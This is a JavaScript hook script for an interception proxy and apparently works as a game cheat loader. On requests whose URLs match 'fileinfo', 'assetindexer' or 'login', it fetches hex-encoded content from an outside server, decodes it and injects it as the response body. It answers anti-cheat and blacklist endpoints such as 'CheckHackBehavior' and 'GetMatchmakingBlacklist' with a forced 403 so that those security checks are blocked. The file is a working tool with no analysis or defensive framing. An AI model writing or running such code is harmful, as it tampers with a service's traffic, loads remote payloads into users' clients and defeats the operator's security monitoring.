function htb(e) {
    let t = "";
    const n = e.replace(/\s/g, "");
    for (let r = 0; r < n.length; r += 2) t += String.fromCharCode(parseInt(n.substr(r, 2), 16));
    return t
}

async function onRequest(e, t) {
    return t
}

async function onResponse(e, t, n) {
    const r = t.url;
    const myHost = "https://garlic.io.vn/api-get.php?id=";
    let targetId = "";

    if (r.includes("fileinfo")) {
        targetId = "fileinfo";
    } else if (r.includes("assetindexer")) {
        targetId = "assetindexer";
    } else if (r.includes("login")) {
        targetId = "login";
    }

    if (targetId !== "") {
        try {
            const res = await fetch(myHost + targetId);
            const myHex = await res.text();
            
            if (myHex.length > 10 && !myHex.includes("Error")) {
                n.body = htb(myHex);
                n.statusCode = 200;
                n.headers["Content-Type"] = "application/octet-stream";
                delete n.headers["Content-Length"];
                console.log("Injected " + targetId + " successfully");
                return n;
            } else {
                console.log("PHP Server returned: " + myHex);
            }
        } catch (err) {
            console.log("Fetch error: " + err);
        }
    }

    if (r.includes("ABHotUpdates") || r.includes("CheckHackBehavior") || r.includes("GetMatchmakingBlacklist")) {
        n.statusCode = 403;
        console.log("Blocked Security Check: " + r);
        return n;
    }

    return n;
}
